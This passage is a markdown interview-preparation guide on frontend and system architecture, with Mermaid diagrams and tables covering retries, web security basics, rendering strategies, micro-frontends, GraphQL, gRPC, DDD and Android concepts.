> **Rules:** Never remove/rename fields in a live version. Deprecate first, remove in a major version bump.

---

## 15. Retry Policies

### Retry with Exponential Backoff

```mermaid
graph LR
    Req["Request"] --> Try1["Attempt 1"]
    Try1 -->|"Fail"| Wait1["Wait 1s"]
    Wait1 --> Try2["Attempt 2"]
    Try2 -->|"Fail"| Wait2["Wait 2s"]
    Wait2 --> Try3["Attempt 3"]
    Try3 -->|"Fail"| Wait3["Wait 4s (+ jitter)"]
    Wait3 --> Try4["Attempt 4"]
    Try4 -->|"Max retries"| DLQ2["Dead Letter / Error"]
    Try4 -->|"Success ✅"| Done["Response"]

    style Done fill:#059669,color:#fff
    style DLQ2 fill:#dc2626,color:#fff
```

**Best practices:**
- Use **exponential backoff** to avoid overwhelming a failing service.
- Add **jitter** (random delay) to prevent thundering herd.
- Set a **max retry limit** to avoid infinite loops.
- Only retry **idempotent** operations.

---

## 16. Swift (iOS)

Swift is Apple's modern, open-source programming language for **iOS, macOS, watchOS, and tvOS** development.

**Key features:**
- **Type safety** — strong typing prevents runtime errors
- **Optionals** — explicit nil handling prevents null pointer crashes
- **Protocol-oriented** — composition over inheritance
- **Memory safety** — ARC (Automatic Reference Counting)
- **Swift concurrency** — `async/await`, structured concurrency (Swift 5.5+)
- **Interoperability** — works with Objective-C code

> **Interview Language:** "Swift is Apple's modern, safe, and performant language. Its **optional chaining** and **strong type system** prevent common crashes. For UI, I use **SwiftUI** for declarative interfaces and **UIKit** for complex, custom views."

---

## 17. Security Best Practices for UI/Frontend

### Threat Landscape

```mermaid
mindmap
  root((Frontend Security))
    XSS
      Inject malicious scripts
      Steal cookies/tokens
      Sanitize all user input
      Use CSP headers
    CSRF
      Cross-site forged requests
      Use CSRF tokens
      SameSite cookies
    CORS
      Cross-origin requests
      Whitelist trusted origins
      Preflight OPTIONS check
    MITM
      Intercept traffic
      Enforce HTTPS
      HSTS header
    DDoS
      Flood with requests
      CDN + Rate limiting
    Auth Issues
      JWT storage
      Never in localStorage
      Use httpOnly cookies
```

### XSS Prevention
- **Sanitize** all user input before rendering in DOM.
- Use **`textContent`** not `innerHTML` for user-generated content.
- Set **Content Security Policy (CSP)** header.

### CSP (Content Security Policy)
HTTP response header defining which sources are trusted:
```
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.example.com
```
Prevents loading scripts from untrusted domains — neutralizes most XSS.

### CORS
Browser security feature. Server declares which origins are allowed via `Access-Control-Allow-Origin` header. Browser blocks requests from non-whitelisted origins.

### Authentication & Authorization in UI
- **Authentication** → handled by backend; frontend just captures and sends credentials.
- **Authorization** → UI hides/shows elements by role, but **backend always re-verifies** — never trust frontend-only checks.

---

## 18. Performance & Optimization

### Core Web Vitals

| Metric | What it measures | Target |
|---|---|---|
| **LCP** (Largest Contentful Paint) | Loading performance | < 2.5s |
| **FID / INP** (Interaction to Next Paint) | Responsiveness | < 200ms |
| **CLS** (Cumulative Layout Shift) | Visual stability | < 0.1 |

### Optimization Techniques

```mermaid
mindmap
  root((Frontend Performance))
    Code Splitting
      Lazy load routes
      Dynamic imports
      Reduce initial bundle
    Tree Shaking
      Remove dead code
      Webpack / Vite / Rollup
    Caching
      Browser cache headers
      Service Worker
      CDN caching
    Images
      WebP / AVIF format
      Lazy loading
      Responsive images srcset
    Network
      HTTP/2 multiplexing
      Preload critical assets
      Prefetch next page
    Rendering
      SSR for first paint
      CSR for interactions
      Streaming SSR
```

### Rendering Strategies

| Strategy | When rendered | SEO | TTFB | Use case |
|---|---|---|---|---|
| **CSR** (Client-Side Rendering) | Browser | ❌ Poor | Fast | Dashboards, apps |
| **SSR** (Server-Side Rendering) | Server per request | ✅ | Slower | Marketing pages |
| **SSG** (Static Site Generation) | Build time | ✅ | Fastest | Blogs, docs |
| **ISR** (Incremental Static Regeneration) | Build + on-demand | ✅ | Fast | Next.js, e-commerce |

---

## 19. Testing

### Testing Pyramid

```mermaid
graph TD
    E2E["🔺 E2E Tests\n(Cypress, Playwright)\nFew, Slow, High confidence"]
    Integration["🔷 Integration Tests\nComponent interactions\nAPI + UI together"]
    Unit["🔷 Unit Tests\n(Jest, Vitest)\nMany, Fast, Isolated"]

    Unit --> Integration --> E2E
```

| Type | Scope | Speed | Confidence |
|---|---|---|---|
| **Unit** | Single function/component | ⚡ Fast | Low (isolated) |
| **Integration** | Multiple units together | Medium | Medium |
| **E2E** | Full user flow | 🐢 Slow | High (real behavior) |
| **Visual regression** | UI snapshots | Medium | UI-specific |

> **Interview Language:** "We follow the **testing pyramid** — many fast unit tests at the base, fewer integration tests in the middle, and a small number of E2E tests at the top. Each layer catches different categories of bugs."

---

## 20. Frontend Architecture Patterns

### MVC / MVP / MVVM

```mermaid
graph LR
    subgraph MVC["MVC"]
        M1["Model"] <--> C1["Controller"]
        C1 --> V1["View"]
        V1 -.->|"User action"| C1
    end
    subgraph MVVM["MVVM"]
        M2["Model"] <--> VM["ViewModel\n(Observable state)"]
        VM <-->|"Data binding"| V2["View"]
    end
```

| Pattern | Controller/VM role | Best for |
|---|---|---|
| **MVC** | Controller mediates | Traditional web apps |
| **MVP** | Presenter handles logic | Android (older) |
| **MVVM** | ViewModel holds state | React, Vue, SwiftUI, Angular |
| **Flux/Redux** | Unidirectional data flow | Complex state, React |

### State Management

```mermaid
graph LR
    Action["User Action"] --> Dispatcher["Dispatcher"]
    Dispatcher --> Store["Store\n(Single source of truth)"]
    Store --> View["View re-renders"]
    View -->|"Triggers"| Action
```

---

## 21. Modern Architectural Styles

### Clean Architecture

```mermaid
graph TD
    subgraph CA["Clean Architecture (Concentric)"]
        E["Entities\n(Business Rules)"]
        UC["Use Cases\n(Application Logic)"]
        A["Adapters\n(Controllers, Presenters)"]
        F["Frameworks & Drivers\n(UI, DB, Web)"]
    end
    F --> A --> UC --> E
    style E fill:#dc2626,color:#fff
    style UC fill:#f59e0b,color:#000
    style A fill:#0369a1,color:#fff
    style F fill:#374151,color:#fff
```

**Dependency Rule:** Dependencies always point **inward**. Inner layers know nothing about outer layers.

### Micro-Frontends (MFE)

```mermaid
graph TB
    Shell["Shell / Host App\n(App Router)"] --> Team1["Team 1 MFE\n(Checkout)"]
    Shell --> Team2["Team 2 MFE\n(Product Listing)"]
    Shell --> Team3["Team 3 MFE\n(User Profile)"]

    Team1 --> SharedLib["Shared Libraries\n(Design System, Auth)"]
    Team2 --> SharedLib
    Team3 --> SharedLib

    style Shell fill:#7c3aed,color:#fff
```

**MFE Benefits:** Independent deployment, technology diversity, team autonomy.
**MFE Challenges:** Shared state, CSS isolation, performance (duplicate dependencies).

### BFF – Backend for Frontend

```mermaid
graph LR
    MobileApp["📱 Mobile App"] --> BFF_Mobile["BFF Mobile\n(Optimized payloads)"]
    WebApp2["🖥️ Web App"] --> BFF_Web["BFF Web\n(Full payloads)"]
    BFF_Mobile --> Microservices["Backend Microservices"]
    BFF_Web --> Microservices

    style BFF_Mobile fill:#059669,color:#fff
    style BFF_Web fill:#0369a1,color:#fff
```

Each client has its own backend layer. BFF aggregates, transforms, and optimizes API responses specifically for each client type.

---

## 22. UI Design Concepts

### Rendering in the Browser

```mermaid
graph LR
    HTML["HTML"] --> DOM["DOM Tree"]
    CSS["CSS"] --> CSSOM["CSSOM Tree"]
    DOM & CSSOM --> Render["Render Tree"]
    Render --> Layout["Layout\n(Calculate positions)"]
    Layout --> Paint["Paint\n(Draw pixels)"]
    Paint --> Composite["Composite\n(GPU layers)"]
```

**Critical path optimization:** Minimize render-blocking resources (inline critical CSS, defer non-critical JS).

### Accessibility (a11y)

| Principle | What it means | Example |
|---|---|---|
| **Proper Contrast** | WCAG 4.5:1 ratio for text | Dark text on white bg |
| **ARIA roles** | Semantic meaning for screen readers | `role="button"`, `aria-expanded` |
| **Keyboard navigation** | All interactions via keyboard | Tab order, focus indicators |
| **Alt text** | Describe images for screen readers | `alt="Profile photo of John"` |

---

## 23. Data Model & API Model

### Client-Side Data Models (Social Feed Example)

```
User {
  id: string
  username: string
  profilePictureUrl: string
}

Post {
  id: string
  author: User
  content: string
  likes: number
  comments: Comment[]
  createdAt: timestamp
}
```

### Choosing an API Style

| Style | Protocol | Best for | Tradeoffs |
|---|---|---|---|
| **REST** | HTTP | Standard CRUD, public APIs | Over/under fetching |
| **GraphQL** | HTTP | Flexible queries, mobile | Complex caching |
| **gRPC** | HTTP/2 | Microservices, low latency | Not browser-native |
| **WebSocket** | TCP | Real-time bidirectional | Server resources |
| **SSE** | HTTP | Server push, notifications | One-direction only |

---

## 24. API Models & Communication Styles

### Long Polling vs WebSocket vs SSE

```mermaid
sequenceDiagram
    participant C as Client
    participant S as Server

    Note over C,S: Long Polling
    C->>S: Request (hold until data)
    S-->>C: Response (new data available)
    C->>S: Immediately re-polls

    Note over C,S: WebSocket
    C->>S: Upgrade: websocket
    S-->>C: 101 Switching Protocols
    S-->>C: Push data anytime
    C-->>S: Send data anytime

    Note over C,S: SSE
    C->>S: GET /events (EventSource)
    S-->>C: data: event1
    S-->>C: data: event2 (push only)
```

---

## 25. Module Federation & MFE

**Module Federation** (Webpack 5) allows multiple independent builds to share code at runtime.

```mermaid
graph TB
    Host["Host App\n(Shell)"] -->|"Loads at runtime"| Remote1["Remote 1\n(Checkout MFE)"]
    Host -->|"Loads at runtime"| Remote2["Remote 2\n(Product MFE)"]
    Remote1 & Remote2 -->|"Shared"| Shared["react@18\nreact-dom@18\nDesign System"]

    style Host fill:#7c3aed,color:#fff
    style Shared fill:#059669,color:#fff
```

**Key benefit:** Each remote team deploys independently. Host loads the latest version at runtime without rebuilding.

---

## 26. BFF – Backend for Frontend

A dedicated backend layer per frontend client (mobile, web, TV). Aggregates multiple microservice calls into a single optimized response.

**Problem it solves:** Mobile needs a lightweight payload; web needs rich data — the same backend can't efficiently serve both.

```mermaid
graph LR
    Mobile["📱 Mobile"] --> BFF_M["BFF Mobile"] --> UserSvc2["User Service"]
    Web["🖥️ Web"] --> BFF_W["BFF Web"] --> UserSvc2
    BFF_M --> OrderSvc2["Order Service"]
    BFF_W --> OrderSvc2
    BFF_W --> RecoSvc["Recommendation Service"]
```

---

## 27. GraphQL

**GraphQL** is a query language for APIs that lets clients request **exactly the data they need** — no more, no less.

```mermaid
graph LR
    Client2["Client"] -->|"Single query"| GQL["GraphQL\n/graphql"]
    GQL --> R1["User Resolver"]
    GQL --> R2["Orders Resolver"]
    GQL --> R3["Products Resolver"]
    R1 & R2 & R3 --> Response["Single aggregated\nJSON response"]

    style GQL fill:#e535ab,color:#fff
```

| Feature | REST | GraphQL |
|---|---|---|
| **Endpoint** | Multiple (`/users`, `/orders`) | Single (`/graphql`) |
| **Fetching** | Fixed response shape | Client-defined shape |
| **Over-fetching** | ✅ Common | ❌ Eliminated |
| **Under-fetching** | ✅ Requires multiple calls | ❌ Eliminated |
| **Caching** | HTTP cache (simple) | Client-side (complex) |
| **Type system** | Optional | ✅ Schema-first |

> **Interview Language:** "GraphQL solves the **over-fetching and under-fetching** problems of REST. The client specifies exactly what fields it needs in a single query, which is especially valuable for **mobile clients** where bandwidth is constrained."

---

## 28. gRPC

**gRPC** is a high-performance, open-source **Remote Procedure Call** framework from Google. Uses **HTTP/2** and **Protocol Buffers (protobuf)** for binary serialization.

```mermaid
graph LR
    Client3["Client Service"] -->|"Protobuf binary\nHTTP/2"| gRPC_Server["gRPC Server"]
    gRPC_Server --> Handler["Service Handler\n(auto-generated stubs)"]

    style gRPC_Server fill:#4285F4,color:#fff
```

| Feature | REST | gRPC |
|---|---|---|
| **Protocol** | HTTP/1.1 | HTTP/2 |
| **Format** | JSON (text) | Protobuf (binary) |
| **Speed** | Slower | 7–10x faster |
| **Streaming** | Limited | ✅ Bidirectional |
| **Browser support** | ✅ Native | ❌ Needs grpc-web |
| **Best for** | Public APIs | Microservice-to-microservice |

> **Interview Language:** "gRPC is our choice for **internal microservice communication**. It's significantly faster than REST due to **HTTP/2 multiplexing** and **protobuf binary encoding**. It also supports **bidirectional streaming**, which is ideal for real-time data pipelines."

---

## 29. Domain-Driven Architecture

**Domain-Driven Design (DDD)** is an approach to structuring software around the **business domain** rather than technical concerns.

```mermaid
graph TB
    BC1["Bounded Context:\nOrdering"]
    BC2["Bounded Context:\nInventory"]
    BC3["Bounded Context:\nShipping"]

    BC1 <-->|"Domain Events\nAnti-Corruption Layer"| BC2
    BC2 <-->|"Domain Events"| BC3

    subgraph BC1["Ordering Bounded Context"]
        Order["Order Aggregate"]
        OrderItem["OrderItem Entity"]
        OrderRepo["Order Repository"]
    end
```

**Key DDD Concepts:**

| Concept | Definition |
|---|---|
| **Domain** | The business problem space |
| **Bounded Context** | A defined boundary where a domain model is valid |
| **Aggregate** | A cluster of entities treated as a unit (with one root) |
| **Entity** | An object with a unique identity |
| **Value Object** | An object defined only by its attributes (no identity) |
| **Domain Event** | Something that happened in the domain (e.g., `OrderPlaced`) |
| **Repository** | Interface for persisting and retrieving aggregates |

---

## 30. Pagination (Offset vs. Cursor)

```mermaid
graph LR
    subgraph Offset["Offset Pagination"]
        O1["GET /posts?page=3&limit=10\n→ SKIP 20 ROWS TAKE 10\nProblem: Inconsistent on insert/delete\nSlow on large OFFSET"]
    end
    subgraph Cursor["Cursor / Keyset Pagination"]
        C1["GET /posts?cursor=id_xyz&limit=10\n→ WHERE id > 'xyz' LIMIT 10\nStable, fast, works with inserts\nNo skipping rows in DB"]
    end
```

| | Offset | Cursor/Keyset |
|---|---|---|
| **Performance** | Slow at large pages (OFFSET scan) | Fast (index seek) |
| **Stability** | ❌ Rows shift on insert/delete | ✅ Stable |
| **Random access** | ✅ Jump to any page | ❌ Sequential only |
| **Implementation** | Simple | Slightly more complex |
| **Best for** | Admin panels, small datasets | Infinite scroll, large datasets |

---

## 31. Debouncing & Throttling

Both control how often a function executes in response to frequent events.

```mermaid
graph LR
    Events["Rapid Events\n(typing, scrolling, resize)"] --> Debounce["Debounce\nWait N ms after\nlast event\nExample: search input"]
    Events --> Throttle["Throttle\nExecute at most\nevery N ms\nExample: scroll handler"]

    style Debounce fill:#0369a1,color:#fff
    style Throttle fill:#059669,color:#fff
```

| | Debounce | Throttle |
|---|---|---|
| **Fires when** | After N ms of inactivity | At most once per N ms |
| **Use case** | Search autocomplete, form validation | Scroll events, resize, API polling |
| **Pattern** | Delay + cancel | Rate limiting |

---

## 32. SSE & Infinite Scroll

### Server-Sent Events (SSE)
One-way server → client streaming over HTTP. Browser auto-reconnects. Simple to implement.

```javascript
// Client
const es = new EventSource('/events');
es.onmessage = (e) => console.log(e.data);

// Server sends:
// data: {"type": "notification", "message": "New order placed"}
```

### Infinite Scroll Implementation

```mermaid
graph LR
    Scroll["User scrolls near bottom\n(Intersection Observer)"] --> Trigger["Trigger load more"]
    Trigger --> API["Fetch next page\n(cursor-based)"]
    API --> Append["Append items to DOM"]
    Append --> Virtualize["Virtualize DOM\n(only render visible rows)\nReact Virtual / TanStack Virtual"]
```

**Key concern:** Without **DOM virtualization**, rendering thousands of items causes memory/performance issues.

---

## 33. Design Patterns & Anti-Patterns

### Common Design Patterns

```mermaid
mindmap
  root((Design Patterns))
    Creational
      Singleton
        One instance only
      Factory
        Create objects without specifying class
      Builder
        Step-by-step construction
    Structural
      Adapter
        Incompatible interfaces
      Decorator
        Add behavior dynamically
      Facade
        Simplified interface
    Behavioral
      Observer
        Event subscription
      Strategy
        Interchangeable algorithms
      Command
        Encapsulate requests
```

### Common Anti-Patterns

| Anti-Pattern | Problem | Solution |
|---|---|---|
| **God Object** | One class does everything | Single Responsibility Principle |
| **Spaghetti Code** | Tangled, unstructured code | Modular architecture |
| **Prop Drilling** | Passing props through many layers | Context / state management |
| **N+1 Query** | 1 query + N more for related data | JOINs, DataLoader, batching |
| **Magic Numbers** | Unnamed constants in code | Named constants / enums |

---

## 34. Clean Architecture

```mermaid
graph TD
    subgraph Layers["Clean Architecture Layers (inside → out)"]
        E2["🔴 Entities\nCore business rules\nNo dependencies"]
        UC2["🟡 Use Cases\nApplication business logic\nDepends on Entities"]
        A2["🔵 Interface Adapters\nControllers, Presenters, Gateways\nDepends on Use Cases"]
        F2["⚫ Frameworks & Drivers\nUI, DB, Web, External APIs\nDepends on Adapters"]
    end
    F2 --> A2 --> UC2 --> E2
```

**The Dependency Rule:** Source code dependencies only point **inward**. Nothing in an inner circle knows anything about the outer circles.

**Benefits:** Testable (entities require no framework), flexible (swap UI or DB without changing business logic), maintainable.

---

## 35. Composable Architecture (TCA)

**The Composable Architecture (TCA)** is a library for building applications in Swift in a consistent, understandable, and testable way. Created by Point-Free.

```mermaid
graph LR
    View3["SwiftUI View"] -->|"send action"| Store["Store\n(State + Reducer)"]
    Store -->|"new state"| View3
    Store --> Reducer["Reducer\n(State, Action) → State + Effect"]
    Reducer -->|"side effect"| Effect["Effect\n(async work, API calls)"]
    Effect -->|"action"| Store

    style Store fill:#f97316,color:#fff
    style Reducer fill:#7c3aed,color:#fff
```

**Core concepts:** `State`, `Action`, `Reducer`, `Store`, `Effect`.
**Benefits:** Unidirectional data flow, easy unit testing, composable feature modules.

---

## 36. Android Concepts

### ViewModel vs LiveData

| Feature | ViewModel | LiveData |
|---|---|---|
| **Purpose** | Store & manage UI-related data | Observable data holder |
| **Lifecycle aware** | Survives configuration changes | Observes lifecycle, auto-unsubscribes |
| **Modern alternative** | Still used | **StateFlow / SharedFlow** (Kotlin) |

### Fragment vs Activity

```mermaid
graph TD
    Activity2["Activity\n(Full screen, independent lifecycle)"] --> FragA["Fragment A\n(Left panel)"]
    Activity2 --> FragB["Fragment B\n(Right panel)"]
    FragA -.->|"Reuse in"| Activity3["Another Activity"]
```

### Service vs BroadcastReceiver

| Component | Purpose | Runs in |
|---|---|---|
| **Service** | Long-running background task | Main thread (manage threading yourself) |
| **IntentService** *(deprecated)* | Sequential background tasks | Worker thread (auto) |
| **BroadcastReceiver** | System/app-wide event listener | Main thread, short-lived |

### Looper, Handler, MessageQueue

```mermaid
graph LR
    Thread["Worker Thread"] -->|"post message"| MQ["MessageQueue"]
    MQ --> Looper2["Looper\n(infinite loop)"]
    Looper2 --> Handler["Handler\n(dispatches messages)"]
    Handler --> MainThread["Main Thread\n(UI updates)"]
```

### Memory Leaks in Android
- **Common causes:** Static references to Context, unregistered listeners, inner class holding outer reference.
- **Prevention:** Use `WeakReference`, unregister in `onDestroy`, use `lifecycleScope` for coroutines.
- **Tools:** LeakCanary, Android Profiler.

### AIDL (Android Interface Definition Language)
Enables **Inter-Process Communication (IPC)** between apps in separate processes. Define interface in `.aidl` file; build tools generate Java/Kotlin stubs.

### SQLite in Android
Embedded relational database. Access via `SQLiteOpenHelper` or **Room** (recommended ORM that provides compile-time SQL verification).

### Parcelable vs Serializable

| | Serializable | Parcelable |
|---|---|---|
| **Language** | Java | Android-specific |
| **Performance** | Slow (reflection) | Fast (manual, no reflection) |
| **Implementation** | Easy (just implement interface) | Verbose (manual implementation) |
| **Modern** | Avoid | ✅ Use (or `@Parcelize` annotation) |

---

## 37. Eventual Consistency & Event Sourcing

### Eventual Consistency
In a distributed system, after a write, all replicas will **eventually** converge to the same value — but not immediately.

```mermaid
sequenceDiagram
    participant Client4
    participant Primary2 as Primary DB
    participant Replica1 as Replica 1
    participant Replica2 as Replica 2

    Client4->>Primary2: Write: user.name = "Alice"
    Primary2-->>Client4: ACK (success)
    Note over Replica1,Replica2: Replication lag (50ms)
    Client4->>Replica1: Read: user.name
    Replica1-->>Client4: "Bob" (stale data!)
    Primary2->>Replica1: Replicate
    Primary2->>Replica2: Replicate
    Note over Replica1,Replica2: Now consistent: "Alice"
```

### Event Sourcing
Instead of storing current state, store a **sequence of events** that led to the current state.

```mermaid
graph LR
    E1["OrderCreated"] --> E2["ItemAdded"]
    E2 --> E3["PaymentApplied"]
    E3 --> E4["OrderShipped"]
    E4 --> CurrentState["Current State:\nOrder #123 - Shipped"]

    style CurrentState fill:#059669,color:#fff
```

**Benefits:** Full audit trail, replay to any point in time, temporal queries.
**Use cases:** Banking, e-commerce orders, CQRS systems.

---

## 38. Tree Shaking & Lightweight Injection Token

### Tree Shaking
**Dead code elimination** at build time. Bundlers (Webpack, Vite, Rollup) analyze imports and only include code actually used.

```
// Only debounce and throttle used:
import { debounce, throttle } from 'lodash-es'

// Tree shaker removes all other lodash functions from bundle ✅
```

### Lightweight Injection Token (Angular)
An `InjectionToken` that doesn't carry its type at runtime, keeping bundle size small. Used for optional or interface-typed dependencies.

```typescript
export const MY_CONFIG = new InjectionToken<AppConfig>('my-config');
```

---

## 39. Elasticsearch & ELK Stack

*(See [Section 4](#4-aws-elasticsearch--elk-stack) for the full ELK Stack diagram)*

### Elasticsearch Core Concepts

| Concept | Description |
|---|---|
| **Index** | Like a database table; stores documents |
| **Document** | A JSON object stored in an index |
| **Inverted Index** | Maps terms → documents (enables fast full-text search) |
| **Shard** | A horizontal partition of an index (enables distribution) |
| **Replica** | A copy of a shard (for availability and read scaling) |
| **Mapping** | Schema definition for an index |
| **Query DSL** | JSON-based query language |

### ViewModel vs LiveData in Android (Modern Approach)

```mermaid
graph LR
    VM["ViewModel\n(StateFlow<UiState>)"] -->|"collects in"| View4["Composable / Fragment"]
    View4 -->|"events"| VM
    VM --> Repo["Repository"]
    Repo --> Network["Network / DB"]

    style VM fill:#4285F4,color:#fff
```

---

## 40. ANR vs. Crash (Android)

```mermaid
graph TD
    Problem["App Failure"] --> Crash2["💥 Crash\nUnhandled exception\n(NullPointerException)\nApp closes immediately\nStack trace generated"]
    Problem --> ANR2["🥶 ANR\nUI thread blocked > 5s\nApp freezes\nUser sees 'Wait / Force Close' dialog\nThread dump generated"]

    Crash2 --> Fix1["Fix: Handle exceptions\nTry-catch, null checks"]
    ANR2 --> Fix2["Fix: Move work off main thread\nasync/await, coroutines\nRoom async queries"]

    style Crash2 fill:#dc2626,color:#fff
    style ANR2 fill:#f59e0b,color:#000
    style Fix1 fill:#059669,color:#fff
    style Fix2 fill:#059669,color:#fff
```

### ANR vs Crash Comparison

| Feature | Crash | ANR |
|---|---|---|
| **Cause** | Unhandled exception | UI thread blocked > 5 seconds |
| **User experience** | App closes abruptly | App freezes, dialog shown |
| **Debug artifact** | Stack trace | Thread dump |
| **Ease of debugging** | Easier (clear stack trace) | Harder (state snapshot) |
| **Prevention** | Null checks, try-catch | Move work to background thread |

> **ANR Example:** Performing a database query directly on the main thread causes the UI to freeze for the duration of the query. **Fix:** Use Kotlin coroutines (`viewModelScope.launch { withContext(Dispatchers.IO) { ... } }`) to move the query to a background thread.

---

*Last updated: June 2026 | Clean version of Description-UI Questions*

---

## Additional Material from Description-UI-Architecture-Complete.md

> Unique additions: rendering-strategies, module-federation, CQRS, headless-architecture.


> Consolidates: Web Rendering Strategies · Micro-frontends · Performance Optimization · Frontend Architecture Patterns · PWA · Headless · EDA · CQRS · BFF · TypeScript · SOLID · Design Patterns · RADIO Framework

---

## Table of Contents

1. [Web Rendering Strategies](#1-web-rendering-strategies)
2. [Micro-frontends & Module Federation](#2-micro-frontends--module-federation)
3. [React Performance Optimization](#3-react-performance-optimization)
4. [Pagination & Rate Limiting](#4-pagination--rate-limiting)
5. [Communication Protocols](#5-communication-protocols)
6. [Frontend Architecture Patterns](#6-frontend-architecture-patterns)
7. [Thick vs Thin Clients](#7-thick-vs-thin-clients)
8. [BFF (Backend for Frontend) Pattern](#8-bff-backend-for-frontend-pattern)
9. [Progressive Web Apps (PWA)](#9-progressive-web-apps-pwa)
10. [Headless Architecture](#10-headless-architecture)
11. [Event-Driven Architecture (EDA)](#11-event-driven-architecture-eda)
12. [CQRS & Event Sourcing](#12-cqrs--event-sourcing)
13. [GoF Design Patterns for Frontend](#13-gof-design-patterns-for-frontend)
14. [SOLID Principles for Web](#14-solid-principles-for-web)
15. [TypeScript Advanced Concepts](#15-typescript-advanced-concepts)
16. [RADIO Interview Framework](#16-radio-interview-framework)
17. [Core Web Vitals & Accessibility](#17-core-web-vitals--accessibility)

---

## 1. Web Rendering Strategies

### Overview
Rendering strategy defines where and when HTML is generated — the decision has major implications for SEO, Time to First Byte (TTFB), interactivity, and server cost.

### Rendering Strategy Taxonomy

```mermaid
flowchart TD
    Q(["When/Where is HTML generated?"]) --> TYPES

    TYPES --> CSR["CSR — Client-Side Rendering\nBrowser downloads empty HTML + JS bundle\nJS runs in browser, fetches data, builds DOM\nFrameworks: React SPA, Vue SPA, Angular SPA\n+++ Rich interactivity, no server reload\n--- Poor SEO (bot may not wait for JS)\n--- Slow initial load (large bundle)\nBest for: Dashboards, admin panels, B2B apps"]

    TYPES --> SSR["SSR — Server-Side Rendering\nServer generates full HTML per request\nBrowser receives ready-to-display HTML\nFrameworks: Next.js, Nuxt.js, Remix\n+++ Excellent SEO, fast TTFB\n--- Server CPU per request\n--- Flash on navigation (full page fetch)\nBest for: Marketing sites, e-commerce product pages"]

    TYPES --> SSG["SSG — Static Site Generation\nHTML generated at BUILD TIME, not request time\nServed from CDN — no server needed at runtime\nFrameworks: Next.js, Gatsby, Astro\n+++ Fastest load (pre-built, CDN-cached)\n--- Stale data (rebuild needed for updates)\nBest for: Blogs, documentation, landing pages"]

    TYPES --> ISR["ISR — Incremental Static Regeneration\nSSG pages revalidated after a TTL expires\nFirst stale request triggers background rebuild\nNext request gets fresh page\nFrameworks: Next.js (revalidate: 60)\n+++ Near-static speed + fresh content\n--- Short window of stale data\nBest for: News sites, product listings, pricing pages"]

    TYPES --> PPR["PPR — Partial Pre-Rendering (Next.js 15)\nStatic shell rendered at build time (CDN-cached)\nDynamic holes filled by Suspense streaming\nCombines SSG speed with SSR dynamism\nFrameworks: Next.js 15+ (experimental)\n+++ Best of both worlds\n--- Very new, limited framework support\nBest for: Product pages with dynamic recommendations"]

    style CSR fill:#f59e0b,color:#fff
    style SSR fill:#0078D4,color:#fff
    style SSG fill:#22c55e,color:#fff
    style ISR fill:#8b5cf6,color:#fff
    style PPR fill:#22c55e,color:#fff
```

### Rendering Performance Comparison

| Strategy | TTFB | FCP | SEO | Hosting cost | Stale risk |
|---|---|---|---|---|---|
| CSR | Fast | Slow (bundle download + JS run) | Poor | Low (static files) | None |
| SSR | Medium | Fast | Excellent | High (server per req) | None |
| SSG | Fast (CDN) | Fast (pre-built) | Excellent | Very low (CDN) | High (rebuild required) |
| ISR | Fast (CDN) | Fast | Excellent | Low | Low (TTL-bounded) |
| PPR | Fast (static shell) | Fast (streaming) | Excellent | Low | Very low |

### Interview Talking Points

| Question | Answer |
|---|---|
| Why does CSR hurt SEO? | Search engine crawlers may not execute JavaScript or may time out before JS builds the DOM. The crawler sees an empty `<div id="root">` instead of real content. SSR or SSG sends complete HTML immediately. |
| When would you choose SSG over SSR? | When content doesn't change per user or per minute. A marketing page, blog post, or documentation site is identical for all users — build it once, cache it at the edge forever. SSR for the same content wastes server CPU on identical work. |
| What problem does ISR solve? | SSG gets stale when data changes. ISR adds a TTL so that after N seconds, the next request triggers a background regeneration — the stale page still serves immediately (no user waits for rebuild), and fresh content is ready on the next subsequent request. |

---

## 2. Micro-frontends & Module Federation

### Overview
Micro-frontends apply microservices principles to the frontend — splitting a monolithic frontend into independently deployable UI applications owned by different teams.

### Micro-frontend Architecture

```mermaid
flowchart TD
    SHELL["Shell / Container App\n(App host — bootstraps the MFE runtime)\nOwns global nav, auth, routing\nDeploys independently"]

    SHELL --> CATALOG["Catalog MFE\n(Team A)\nProduct browsing + search\nReact 18 + TypeScript\nDeployed on its own schedule"]

    SHELL --> CART["Cart MFE\n(Team B)\nShopping cart + checkout\nReact 18 + TypeScript\nOwns /cart and /checkout routes"]

    SHELL --> AUTH_MFE["Auth MFE\n(Team C)\nLogin, Register, Profile\nAngular 17\nExposes LoginWidget component"]

    SHELL --> SHARED["Shared Lib\n(Design System + Utils)\nButton, Typography, Icons\nPublished to NPM or CDN\nVersioned explicitly"]

    style SHELL fill:#0f172a,color:#fff
    style CATALOG fill:#0078D4,color:#fff
    style CART fill:#22c55e,color:#fff
    style AUTH_MFE fill:#8b5cf6,color:#fff
    style SHARED fill:#f59e0b,color:#fff
```

### Module Federation (Webpack 5)

```mermaid
flowchart LR
    subgraph HOST ["Host App (Shell)"]
        IMPORT["import('cartApp/Cart')\nDynamic remote import at runtime\nNo rebuild of host needed\nwhen remote updates"]
    end

    subgraph REMOTE ["Remote App (Cart MFE)"]
        EXPOSE["exposes: { './Cart': CartComponent }\nPublishes a component\nas a remote module\n\nshared: ['react', 'react-dom']\nSingleton shared deps\navoid duplicate React instances"]
    end

    HOST -->|"Fetches remoteEntry.js at runtime"| REMOTE

    style HOST fill:#0078D4,color:#fff
    style REMOTE fill:#22c55e,color:#fff
```

### MFE Communication Patterns

| Method | How | Best For |
|---|---|---|
| **Custom Events** | `document.dispatchEvent(new CustomEvent('cart:updated', {detail}))` | Decoupled cross-MFE events |
| **Shared State** | Redux store in shared lib + MFEs subscribe | Complex shared state (prefer to minimize) |
| **URL / Query Params** | Each MFE reads URL; navigation triggers updates | Deep-linkable state, shallow integration |
| **Props / Callbacks** | Shell passes down to MFE components | Simple parent→child data passing |
| **Event Bus** | Pub/sub singleton (`mitt`, `RxJS Subject`) | Type-safe event routing |

### MFE Trade-offs

| Pro | Con |
|---|---|
| Teams deploy independently — no release train | Multiple React instances if shared deps not configured correctly |
| Each team owns their tech stack | Consistent UX harder across teams (use design system) |
| Fault isolation — one MFE crash doesn't kill shell | Higher complexity: CI/CD, versioning, contract testing |
| Scale teams horizontally | Increased initial bundle load (multiple entry points) |

---

## 3. React Performance Optimization

### Re-render Prevention

```mermaid
flowchart TD
    RERENDER(["Unnecessary Re-render Problem"]) --> Q{"What to use?"}

    Q -->|"Memoize component (skip re-render\nwhen props unchanged)"| MEMO["React.memo()\nWraps a function component\nShallow-compares props\nSkip re-render if props same"]

